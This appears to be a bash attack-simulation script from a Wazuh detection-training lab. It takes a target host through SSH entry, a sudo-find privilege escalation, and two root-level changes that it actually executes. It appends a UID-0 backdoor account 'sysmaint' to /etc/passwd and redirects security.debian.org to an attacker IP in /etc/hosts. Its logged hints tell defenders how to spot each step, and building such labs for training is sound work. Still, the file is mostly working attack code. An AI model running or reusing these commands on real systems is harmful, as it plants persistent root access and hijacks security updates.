#!/usr/bin/env bash
# Scenario 05: Stealth UID-0 Account Injection & /etc/passwd Tampering (Difficulty: HARD)
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
source "${SCRIPT_DIR}/../lib_attack.sh" 2>/dev/null || source "${SCRIPT_DIR}/lib_attack.sh"

init_attack_log \
  "05_stealth_passwd_backdoor" \
  "Stealth UID-0 Backdoor User Injection in /etc/passwd" \
  "HARD" \
  "Zero network scanning and zero web noise. Performs a single SSH login, escalates via sudo find (Level 3 Rule 5402), and appends a rogue UID 0 root-equivalent account ('sysmaint') into /etc/passwd and /etc/hosts." \
  "Hunt for FIM integrity alerts (Rule 550) on /etc/passwd and /etc/hosts, inspect the 'syscheck.diff' field in Wazuh JSON alerts to spot the rogue UID 0 user 'sysmaint', and audit sudoers."

# Step 1: Silent SSH entry & GTFOBins sudo find escalation
log_step 1 "T1548.003" "5715,5402" \
  "Silent SSH authentication as devuser and immediate GTFOBins root escalation via /usr/bin/find" \
  "sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c '...' \\; -quit"

# Step 2: Inject a rogue UID-0 root user into /etc/passwd (triggers FIM Rule 550 with exact diff)
log_step 2 "T1136.001" "550" \
  "Injection of a rogue UID-0 root-equivalent account ('sysmaint:x:0:0:System Maintenance:/root:/bin/bash') into /etc/passwd" \
  "grep -q '^sysmaint:' /etc/passwd || echo 'sysmaint:x:0:0:System Maintenance:/root:/bin/bash' >> /etc/passwd"
remote_gtfobins_root "grep -q '^sysmaint:' /etc/passwd || echo 'sysmaint:x:0:0:System Maintenance:/root:/bin/bash' >> /etc/passwd" >/dev/null 2>&1 || true

# Step 3: Poison /etc/hosts to redirect security update checks (triggers FIM Rule 550 with diff)
log_step 3 "T1565.001" "550" \
  "Tampering with /etc/hosts to redirect 'security.debian.org' to attacker IP 192.168.122.2" \
  "echo '192.168.122.2 security.debian.org # c2_redirect' >> /etc/hosts"
remote_gtfobins_root "grep -q 'c2_redirect' /etc/hosts || echo '192.168.122.2 security.debian.org # c2_redirect' >> /etc/hosts" >/dev/null 2>&1 || true

finalize_attack_log

